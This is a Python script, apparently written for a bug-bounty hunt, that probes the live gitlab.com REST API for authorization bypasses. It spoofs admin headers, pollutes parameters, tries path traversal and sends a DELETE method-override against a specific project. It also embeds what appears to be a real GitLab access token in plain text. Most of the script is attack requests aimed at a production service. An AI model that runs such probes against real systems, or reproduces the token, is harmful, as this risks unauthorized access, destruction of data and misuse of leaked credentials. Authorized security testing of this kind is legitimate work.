"""
🟣 PARED #5: REST API Authorization Bypass Tester
Test header injection, parameter pollution, method override
"""
import requests
import json

BASE_URL = 'https://gitlab.com/api/v4'
TOKEN = "glpat-iltl1dsjjj-2ABaMJKWn7G86MQp1OmttczIwCw.01.1217gx9x9"

findings = []

print("="*70)
print("🟣 REST API AUTHORIZATION BYPASS TESTER")
print("="*70)
print("Testing: Header injection, Parameter pollution, Method override")
print("="*70)

# TEST 1: Header Injection for Admin Bypass
print("\n[TEST 1] Header Injection (Admin Bypass)")
print("="*60)

admin_headers = [
    {'X-Forwarded-For': '127.0.0.1'},
    {'X-Original-URL': '/admin'},
    {'X-Rewrite-URL': '/admin'},
    {'X-Gitlab-User-Id': '1'},
    {'X-Gitlab-Is-Admin': 'true'},
    {'X-Admin': 'true'},
    {'X-User-Type': 'admin'},
]

for header in admin_headers:
    header_name = list(header.keys())[0]
    
    try:
        # Test en endpoint protegido: /admin/users
        r = requests.get(
            f"{BASE_URL}/users",
            headers=header,
            timeout=5
        )
        
        if r.status_code == 200:
            print(f"   🚨 {header_name}: BYPASS! (200)")
            
            findings.append({
                'type': 'Header Injection Bypass',
                'header': header,
                'severity': 'CRITICAL'
            })
        elif r.status_code == 403:
            print(f"   🔒 {header_name}: Blocked (403)")
        elif r.status_code == 401:
            print(f"   🔒 {header_name}: Auth required (401)")
        else:
            print(f"   ℹ️  {header_name}: {r.status_code}")
    
    except Exception as e:
        print(f"   ❌ {header_name}: {e}")

# TEST 2: Parameter Pollution
print("\n[TEST 2] Parameter Pollution")
print("="*60)

polluted_urls = [
    f"{BASE_URL}/projects?id=1&id=2&id=admin",
    f"{BASE_URL}/users?username=victim&username=admin",
    f"{BASE_URL}/projects/79481552?visibility=public&visibility=private",
]

for url in polluted_urls:
    param = url.split('?')[1].split('&')[0].split('=')[0]
    
    try:
        r = requests.get(url, timeout=5)
        
        if r.status_code == 200:
            print(f"   ⚠️  {param}: Accepted (200)")
        else:
            print(f"   🔒 {param}: {r.status_code}")
    
    except Exception as e:
        print(f"   ❌ {param}: {e}")

# TEST 3: HTTP Method Override
print("\n[TEST 3] HTTP Method Override")
print("="*60)

method_headers = [
    'X-HTTP-Method-Override',
    'X-HTTP-Method',
    'X-Method-Override',
]

for method_header in method_headers:
    try:
        # GET request con header de DELETE
        r = requests.get(
            f"{BASE_URL}/projects/79481552",
            headers={
                'PRIVATE-TOKEN': TOKEN,
                method_header: 'DELETE'
            },
            timeout=5
        )
        
        if r.status_code == 404:
            print(f"   🚨 {method_header}: PROJECT DELETED!")
            
            findings.append({
                'type': 'Method Override',
                'header': method_header,
                'severity': 'CRITICAL'
            })
        elif r.status_code == 200:
            print(f"   🔒 {method_header}: Ignored (200)")
        else:
            print(f"   ℹ️  {method_header}: {r.status_code}")
    
    except Exception as e:
        print(f"   ❌ {method_header}: {e}")

# TEST 4: Content-Type Confusion
print("\n[TEST 4] Content-Type Confusion")
print("="*60)

content_types = [
    'application/json',
    'application/x-www-form-urlencoded',
    'text/xml',
    'application/xml',
]

for ct in content_types:
    try:
        # POST con diferentes Content-Types
        r = requests.post(
            f"{BASE_URL}/projects",
            headers={
                'PRIVATE-TOKEN': TOKEN,
                'Content-Type': ct
            },
            data='{"name": "test"}',
            timeout=5
        )
        
        if r.status_code == 201:
            print(f"   ⚠️  {ct}: Accepted")
        else:
            print(f"   🔒 {ct}: {r.status_code}")
    
    except Exception as e:
        print(f"   ℹ️  {ct}: {e}")

# TEST 5: Path Traversal in API
print("\n[TEST 5] Path Traversal in API Endpoints")
print("="*60)

traversal_paths = [
    '/projects/../users',
    '/projects/..%2f..%2fadmin',
    '/projects/79481552/../../users',
]

for path in traversal_paths:
    try:
        r = requests.get(f"{BASE_URL}{path}", timeout=5)
        
        if r.status_code == 200:
            print(f"   🚨 TRAVERSAL WORKED: {path}")
            
            findings.append({
                'type': 'API Path Traversal',
                'path': path,
                'severity': 'HIGH'
            })
        else:
            print(f"   🔒 Blocked: {path.split('/')[-1]} ({r.status_code})")
    
    except Exception as e:
        print(f"   ❌ Error: {e}")

# REPORTE
print("\n" + "="*70)
print("📊 REST API AUTHORIZATION REPORT")
print("="*70)

if findings:
    print(f"\n🚨 BYPASSES FOUND: {len(findings)}\n")
    
    for finding in findings:
        print(f"   [{finding['severity']}] {finding['type']}")
        print(f"      Details: {finding}")
        print()
else:
    print("\n✅ No REST API authorization bypasses found")
    print("   GitLab has solid API protections\n")

# Guardar
report = {
    'test_type': 'REST API Authorization',
    'total_findings': len(findings),
    'findings': findings
}

with open('GitLabHunt/rest_authz_report.json', 'w') as f:
    json.dump(report, f, indent=2)

print(f"💾 Report saved: GitLabHunt/rest_authz_report.json\n")
